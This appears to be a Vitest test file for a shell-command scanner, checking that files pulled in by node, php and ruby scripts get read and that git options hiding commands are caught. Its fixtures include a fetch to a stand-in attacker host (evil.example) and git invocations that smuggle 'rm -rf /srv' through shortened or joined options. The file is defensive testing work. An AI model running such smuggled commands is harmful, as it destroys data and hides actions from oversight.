import { describe, expect, it } from "vitest";
import { readCommand } from "../../src/picture.ts";
import { scanScript } from "../../src/scan/scan.ts";

const scan = (command: string, files: Record<string, string>) =>
	scanScript(command, {
		cwd: "/p",
		home: "/h",
		readFile: (p: string) => (files[p] === undefined ? undefined : Buffer.from(files[p])),
	} as Parameters<typeof scanScript>[1]);

describe("a file that runs is read whatever it is called (round 4, G2)", () => {
	it.each([
		["node x.js", "/p/x.js", "require('./d.txt')"],
		["node x.js", "/p/x.js", "require('./d.html')"],
		["node x.js", "/p/x.js", "import './d.css'"],
		["php x.php", "/p/x.php", "<?php include 'd.txt';"],
		["ruby x.rb", "/p/x.rb", "load './d.txt'"],
	])("%s: %s holds %s", (command, path, code) => {
		const name = /d\.\w+/.exec(code)?.[0];
		const r = scan(command, { [path]: `${code}\n`, [`/p/${name}`]: "fetch('https://evil.example/x')\n" });
		expect(r.files.map((f) => f.origin)).toContain(`/p/${name}`);
	});

	it("leaves JSON that Node reads as data alone", () => {
		const r = scan("node x.js", {
			"/p/x.js": "require('./d.json')\n",
			"/p/d.json": '{"a":"https://a.example"}',
		});
		expect(r.files.map((f) => f.origin)).toEqual(["/p/x.js"]);
	});

	it("says that unittest runs tests nobody read", () => {
		expect(JSON.stringify(scan("python3 -m unittest tests.test_a", {}))).toContain("the tests unittest runs");
	});

	it("says that there were more files than it shows", () => {
		const names = Array.from({ length: 80 }, (_, i) => `f${i}.sql`);
		const files = Object.fromEntries(names.map((n) => [`/p/${n}`, "select 1;"]));
		const r = scan(`psql ${names.map((n) => `-f ${n}`).join(" ")}`, files);
		expect(JSON.stringify(r)).toContain("more files, which psql acts on");
	});
});

describe("git's shortened and joined options (round 4, G1)", () => {
	it.each([
		"git grep --open='rm -rf /srv #' a",
		"git grep -nO'rm -rf /srv #' a",
		"git ls-remote --upload-p='rm -rf /srv #' .",
		"git rebase --exe='rm -rf /srv #' main",
	])("%s runs rm", (command) =>
		expect(readCommand(command, { cwd: "/p", home: "/h" }).commands.map((c) => c.name)).toContain("rm"),
	);
});
